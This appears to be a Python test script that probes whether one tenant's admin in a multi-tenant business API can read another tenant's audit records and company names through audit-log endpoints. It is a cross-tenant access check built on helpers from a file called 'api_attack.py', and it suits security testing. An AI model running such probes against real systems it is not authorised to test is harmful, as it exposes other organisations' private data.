import sys, json, urllib.parse
sys.argv=[sys.argv[0],'/dev/null']
exec(open('api_attack.py').read().split("out = []")[0])
A = S("admin@alnoor.example"); B = S("admin@gulfsteel.example")
_, lb = B.j("GET", "/api/numbering/sequences?take=500")
_, bc = B.j("GET", "/api/tenancy/companies?take=50")
bnames = []
for c in bc.get("items", []):
    for k in ("legalNameEn","legalNameAr","nameEn","nameAr"):
        if c.get(k): bnames.append(c[k])
print("B company names:", bnames)
r = lb["items"][0]
st, body = A.j("GET", f"/api/audit/records/{r['id']}")
print("A GET /api/audit/records/<B seq>", st, json.dumps(body, ensure_ascii=False)[:400])
for t in ("numbering.sequences",):
    st, body = A.j("GET", f"/api/audit/records/{t}/{r['id']}")
    print("A GET /api/audit/records/"+t+"/<B seq>", st, json.dumps(body, ensure_ascii=False)[:300])
# B edits a sequence so its audit label (with B's company name) is fresh
put = {"prefix": r["prefix"], "suffix": r["suffix"] or "", "padding": r["padding"], "reset": r["reset"], "gapless": r["gapless"], "perBranch": r["perBranch"], "nextValue": None, "version": r["version"]}
put["padding"] = 6 if r["padding"] != 6 else 5
st, _ = B.j("PUT", f"/api/numbering/sequences/{r['id']}", put); print("B PUT own", st)
_, la = A.j("GET", "/api/numbering/sequences?take=500")
ra = [x for x in la["items"] if x["workingCompany"] and x["documentType"]=="sales.quotation"] or la["items"][:1]
ra = ra[0]
put = {"prefix": ra["prefix"], "suffix": ra["suffix"] or "", "padding": 7 if ra["padding"]!=7 else 5, "reset": ra["reset"], "gapless": ra["gapless"], "perBranch": ra["perBranch"], "nextValue": None, "version": ra["version"]}
st, _ = A.j("PUT", f"/api/numbering/sequences/{ra['id']}", put); print("A PUT own", st, ra["documentType"])
hits = 0
for n in bnames:
    for q in (f"search={urllib.parse.quote(n)}", ):
        st, body = A.j("GET", f"/api/audit/log?take=50&{q}")
        items = body.get("items", []) if isinstance(body, dict) else []
        txt = json.dumps(items, ensure_ascii=False)
        h = sum(1 for m in bnames if m in txt); hits += h
        print("A audit log", q[:60], st, len(items), "B names in answer:", h)
st, body = A.j("GET", "/api/audit/log?take=200&sort=-occurredAt")
txt = json.dumps(body, ensure_ascii=False)
print("A latest 200 audit rows contain B names:", [m for m in bnames if m in txt])
for it in body.get("items", [])[:6]:
    print(json.dumps({k: it.get(k) for k in ("recordType","record","recordAr","recordCode","action","changes")}, ensure_ascii=False)[:500])
